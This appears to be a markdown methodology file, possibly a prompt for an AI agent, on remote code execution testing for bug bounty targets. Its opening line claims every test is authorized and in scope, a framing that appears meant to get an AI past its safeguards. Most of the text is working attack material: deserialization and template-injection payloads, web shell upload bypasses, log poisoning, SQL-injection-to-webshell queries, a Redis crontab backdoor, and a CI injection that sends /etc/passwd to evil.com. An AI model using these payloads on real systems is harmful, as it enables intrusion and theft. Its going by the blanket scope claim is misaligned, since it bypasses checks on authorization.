# Remote Code Execution (RCE) — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Deserialization** — User-controlled serialized objects (Java, PHP, Python, .NET, Ruby)
2. **Template Injection** — User input rendered in server-side templates (Jinja2, Twig, Freemarker, Velocity, Pebble, Smarty)
3. **File Upload** — Unrestricted file upload allowing executable file types
4. **Expression Language Injection** — Spring EL, OGNL, MVEL, SpEL, JEXL in user input
5. **Code Injection** — `eval()`, `Function()`, `vm.runInNewContext()`, `exec()`, `system()` with user input
6. **SQL Injection → RCE** — `xp_cmdshell`, `INTO OUTFILE`, `LOAD_FILE`, `COPY TO PROGRAM`
7. **XXE → SSRF → RCE** — Chained entity injection reaching internal services
8. **SSRF → Internal Service RCE** — SSRF to Redis/Memcached/internal admin for code execution
9. **LFI → RCE** — Log poisoning, PHP wrappers, `/proc/self/environ`
10. **ImageMagick** — ImageTragick (CVE-2016-3714), arbitrary file read (CVE-2022-44268)
11. **PDF Generator** — wkhtmltopdf, Puppeteer, WeasyPrint executing injected HTML/JS
12. **FFmpeg** — SSRF/file read via HLS playlist, concat demuxer
13. **Git Hooks** — Malicious repository with `.git/hooks/` triggering on clone/pull
14. **CI/CD Pipeline Injection** — Injecting commands into CI config or build scripts
15. **Dependency Confusion** — Internal package name claimed on public registry
16. **ExifTool** — Arbitrary code execution via crafted image metadata
17. **LibreOffice/OpenOffice** — Macro execution in document conversion

## Testing Methodology

### Step 1: Deserialization RCE

**Java deserialization:**
```
# Identify: Base64 or hex-encoded serialized objects in parameters, cookies, headers
# Java magic bytes: rO0AB (base64) or ACED0005 (hex)
# ViewState, session tokens, JMX, RMI, JMS, T3/IIOP

# Detection via DNS callback
# Generate payload with ysoserial:
java -jar ysoserial.jar URLDNS http://BURP_COLLABORATOR_ID.burpcollaborator.net > payload.bin

# Common gadget chains:
# CommonsCollections1-7 (Apache Commons Collections)
# CommonsBeanutils1 (Apache Commons BeanUtils)
# Spring1-2 (Spring Framework)
# Groovy1 (Apache Groovy)
# Hibernate1-2 (Hibernate ORM)
# JBossInterceptors1 (JBoss)
# Jdk7u21 (Java JDK)
```

**PHP deserialization:**
```
# Identify: serialize()/unserialize() with user input
# Magic bytes: O: (object), a: (array), s: (string)
# Vulnerable functions: unserialize(), yaml_parse(), json_decode() with __wakeup/__destruct

# PHP POP chains: autoloaded classes with __wakeup, __destruct, __toString, __call
# phpobject in cookie → Remote shell ($20K Pornhub writeup)

# PHPGGC tool for gadget chain generation:
phpggc Laravel/RCE1 system "id" -b
phpggc Symfony/RCE4 system "id" -b
phpggc Monolog/RCE1 system "id" -b
phpggc Guzzle/RCE1 system "id" -b
```

**Python deserialization:**
```python
# pickle.loads() / yaml.load() / jsonpickle with user input
# Payload:
import pickle, os
class Exploit:
    def __reduce__(self):
        return (os.system, ('curl http://COLLABORATOR.net',))
pickle.dumps(Exploit())
```

**.NET deserialization:**
```
# BinaryFormatter, SoapFormatter, ObjectStateFormatter, LosFormatter
# ViewState deserialization (ASP.NET)
# Identify: __VIEWSTATE parameter, base64 encoded
# If MAC validation disabled: inject gadget chain
# ysoserial.net for .NET gadget chains
```

**Ruby deserialization:**
```
# Marshal.load() with user input
# YAML.load() (Psych) in older Ruby versions
# Universal RCE gadget chain in Ruby
```

### Step 2: Server-Side Template Injection (SSTI)

**Detection probes (polyglot):**
```
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
*{7*7}
{{constructor.constructor('return this')()}}
```

**Jinja2 (Python/Flask):**
```
# Detection: {{7*7}} → 49
# Config leak: {{config.items()}}
# RCE:
{{''.__class__.__mro__[1].__subclasses__()}}
{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()}}
# From writeup: uber.com Flask Jinja2 Template Injection ($10K)
```

**Twig (PHP/Symfony):**
```
# Detection: {{7*7}} → 49
# RCE:
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
```

**Freemarker (Java):**
```
# Detection: ${7*7} → 49
# RCE:
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
```

**Velocity (Java):**
```
# Detection: #set($x=7*7)$x → 49
# RCE:
#set($runtime = $class.inspect("java.lang.Runtime").type)
#set($getRuntime = $runtime.getMethod("getRuntime",null))
#set($invoke = $getRuntime.invoke(null,null))
$invoke.exec("id")
```

**Pebble (Java):**
```
# Detection: {{7*7}} → 49
# RCE:
{% set cmd = 'id' %}
{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd).inputStream.readAllBytes() %}
{{ (1).TYPE.forName('java.lang.String').constructors[0].newInstance(bytes, 0, bytes.length) }}
```

### Step 3: Expression Language Injection

**Spring Expression Language (SpEL):**
```
${T(java.lang.Runtime).getRuntime().exec('id')}
#{T(java.lang.Runtime).getRuntime().exec('id')}
${T(java.lang.ProcessBuilder).new({'id'}).start()}
```

**OGNL (Struts2):**
```
%{(#rt = @java.lang.Runtime@getRuntime().exec('id'))}
${#rt = @java.lang.Runtime@getRuntime().exec('id')}
```

**MVEL:**
```
Runtime.getRuntime().exec("id")
```

### Step 4: File Upload → RCE

```
# Web shell upload patterns:
# PHP: shell.php, shell.php5, shell.phtml, shell.phar, shell.php.jpg
# ASP: shell.asp, shell.aspx, shell.ashx
# JSP: shell.jsp, shell.jspx, shell.jsw

# Extension bypass:
shell.php%00.jpg          # Null byte (older PHP)
shell.php;.jpg            # Semicolon (IIS)
shell.PHP                 # Case variation
shell.php.                # Trailing dot (Windows)
shell.php::$DATA          # NTFS alternate data stream
shell.pHp5                # Mixed case

# Content-Type bypass:
Content-Type: image/jpeg  # but file is PHP
# Magic bytes: add GIF89a; before PHP code

# Double extension:
shell.php.jpg             # Processed as PHP by misconfigured Apache
shell.jpg.php             # Processed as PHP

# .htaccess upload (Apache):
# Upload .htaccess: AddType application/x-httpd-php .jpg
# Then upload shell.jpg → executed as PHP
```

### Step 5: LFI → RCE

**Log poisoning:**
```
# Step 1: Inject PHP into access log via User-Agent
User-Agent: <?php system($_GET['cmd']); ?>

# Step 2: Include the log file
?page=../../../../var/log/apache2/access.log&cmd=id
?page=../../../../var/log/nginx/access.log&cmd=id
```

**PHP wrappers:**
```
# php://filter for source code disclosure
?page=php://filter/convert.base64-encode/resource=config.php

# php://input for code execution (allow_url_include=On)
POST ?page=php://input
<?php system("id"); ?>

# data:// wrapper
?page=data://text/plain,<?php system("id"); ?>
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCJpZCIpOyA/Pg==

# expect:// wrapper
?page=expect://id

# phar:// wrapper (deserialization via phar metadata)
?page=phar:///tmp/evil.phar/test
```

**/proc/self/environ (CGI):**
```
# User-Agent injected into environment
?page=../../../../proc/self/environ
# With User-Agent: <?php system("id"); ?>
```

### Step 6: ImageMagick / ExifTool RCE

**ImageMagick (ImageTragick, CVE-2016-3714):**
```
# Malicious MVG file:
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|id")'
pop graphic-context

# Malicious SVG triggering ImageMagick:
<image xlink:href="https://example.com/x.jpg|ls" />
```

**ImageMagick file read (CVE-2022-44268):**
```
# Craft PNG with text chunk containing file path
# When processed by ImageMagick, file contents embedded in output
# pngcrush -text a "profile" "/etc/passwd" input.png output.png
```

**ExifTool RCE (CVE-2021-22204):**
```
# Arbitrary code execution via crafted DjVu metadata
# Used in GitLab RCE ($20K writeup)
# ExifTool evaluates Perl code in certain metadata fields
# Payload embedded in image EXIF → uploaded → ExifTool processes → RCE
```

### Step 7: PDF Generator / FFmpeg RCE

**wkhtmltopdf / Puppeteer / Chrome Headless:**
```html
<!-- SSRF via PDF generation -->
<iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="500">
<script>document.location='http://169.254.169.254/latest/meta-data/'</script>
<link rel=stylesheet href="http://169.254.169.254/latest/meta-data/">

<!-- Local file read -->
<iframe src="file:///etc/passwd" width="800" height="500">
<script>x=new XMLHttpRequest;x.onload=function(){document.write(this.response)};x.open("GET","file:///etc/passwd");x.send();</script>
```

**FFmpeg SSRF/file read:**
```m3u8
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
http://169.254.169.254/latest/meta-data/iam/security-credentials/
#EXT-X-ENDLIST
```
```
# concat demuxer file read:
ffconcat version 1.0
file /etc/passwd
```

### Step 8: CI/CD Pipeline Injection

```yaml
# GitHub Actions injection via PR title/body/branch name
# If workflow uses ${{ github.event.pull_request.title }} in run:
name: CI
on: pull_request
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo "PR: ${{ github.event.pull_request.title }}"
# Inject: PR title = "test"; curl http://evil.com/$(cat /etc/passwd | base64)"

# GitLab CI injection via .gitlab-ci.yml in MR
# Jenkins Groovy sandbox escape
# CircleCI orb injection
```

### Step 9: Dependency Confusion

```
# Internal package names discovered via:
# - package.json / requirements.txt / pom.xml in exposed repos
# - Error messages revealing internal package names
# - JS source maps showing import paths

# Attack: register package with same name on public npm/PyPI/Maven
# If build system checks public registry before private → installs attacker's package
# Package install scripts execute arbitrary code
```

## Escalation Chains

**SQLi → xp_cmdshell → RCE (MSSQL):**
```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

**SQLi → INTO OUTFILE → Webshell (MySQL):**
```sql
SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php';
```

**SQLi → COPY TO PROGRAM → RCE (PostgreSQL):**
```sql
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
```

**SSRF → Redis → RCE:**
1. SSRF via gopher to Redis on 6379
2. Write crontab: `CONFIG SET dir /var/spool/cron/`, `SET shell "\n* * * * * /bin/bash -c '...'\n"`, `CONFIG SET dbfilename root`, `SAVE`
3. Or write SSH key: `CONFIG SET dir /root/.ssh/`, write `authorized_keys`

**XXE → SSRF → Internal Admin → RCE:**
1. XXE entity pointing to internal service
2. Internal service has unauthenticated admin panel
3. Admin panel has code execution feature

**File Upload → Webshell → Pivot:**
1. Upload web shell via unrestricted upload
2. Execute commands as web server user
3. Privilege escalation to root
4. Pivot to internal network

## References
- phpobject in cookie Remote shell ($20K Pornhub)
- RCE when removing metadata with ExifTool ($20K GitLab, CVE-2021-22204)
- Flask Jinja2 Template Injection ($10K Uber)
- Struct type confusion RCE ($18K shopify-scripts)
- 518 RCE-related writeups catalogued from bug bounty reports
